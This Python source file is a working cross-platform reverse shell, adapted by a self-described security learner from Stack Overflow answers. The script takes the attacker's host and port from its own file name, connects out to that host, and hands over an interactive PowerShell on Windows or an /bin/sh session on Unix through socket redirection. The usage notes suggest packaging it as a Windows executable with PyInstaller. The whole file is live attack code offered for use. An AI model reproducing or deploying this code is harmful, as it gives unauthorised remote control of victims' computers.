"""
Author: Ukasha Farooq
Note: I'm learning Python alongside Offensive/Defensive Security tooling, This code isn't purely mine.
I just upgraded the code to strength my learning experience.
=============
Original Code:
Linux: https://stackoverflow.com/questions/42469015/python-reverse-shell-without-subprocess
Windows: https://stackoverflow.com/questions/37991717/python-windows-reverse-shell-one-liner
Extra: https://stackoverflow.com/questions/34557198/when-i-use-os-dup2-on-windows-i-get-an-error-oserror-errno-9-bad-file-des
=============
Usage:
    python3 rev_192.168.163.32_9001.py OR you can compile it with Pyinstaller and run on windows as exe.
Make sure to name your file as I did.
=============
Happy Hacking, Coding.
Have fun!
"""

import socket, subprocess, sys, threading, os

# Parsing IP/PORT from file name
fn = os.path.basename(__file__)
stem, _ = os.path.splitext(fn)
prt = stem.split('_')

if len(prt) != 3:
    print("[!] Error: File name format is wrong, rename file to rev_IP_PORT.py/exe/wtv!")
    sys.exit()

# Global var for IP/PORT
h, p = prt[1], int(prt[2])

# Class to handle platform specific connection
class PyPoPe:
    def __init__(self, host, port):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.connect((host, port))

    # To handle reverse shell for windows: https://stackoverflow.com/questions/37991717/python-windows-reverse-shell-one-liner
    def o2p(self, proc):
        while True:
            try:
                data = self.sock.recv(1024)
                if not data: break
                proc.stdin.write(data.decode())
                proc.stdin.flush()
            except: break

    def p2s(self, proc):
        while True:
            try:
                data = proc.stdout.read(1)
                if not data: break
                self.sock.send(data.encode())
            except: break

    def connect_windows(self):
        proc = subprocess.Popen(["C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"], stdout=subprocess.PIPE, stdin=subprocess.PIPE, stderr=subprocess.STDOUT, bufsize=1, text=True)
        for target in [self.o2p, self.p2s]:
            threading.Thread(target=target, args=(proc,), daemon=True).start()
        proc.wait()

    # To handle for Linux: https://stackoverflow.com/questions/42469015/python-reverse-shell-without-subprocess
    def connect_unix(self):
        os.dup2(self.sock.fileno(), 0)
        os.dup2(self.sock.fileno(), 1)
        os.dup2(self.sock.fileno(), 2)
        os.system("/bin/sh -i")

sh = PyPoPe(h, p)
sh.connect_windows() if os.name == 'nt' else sh.connect_unix()
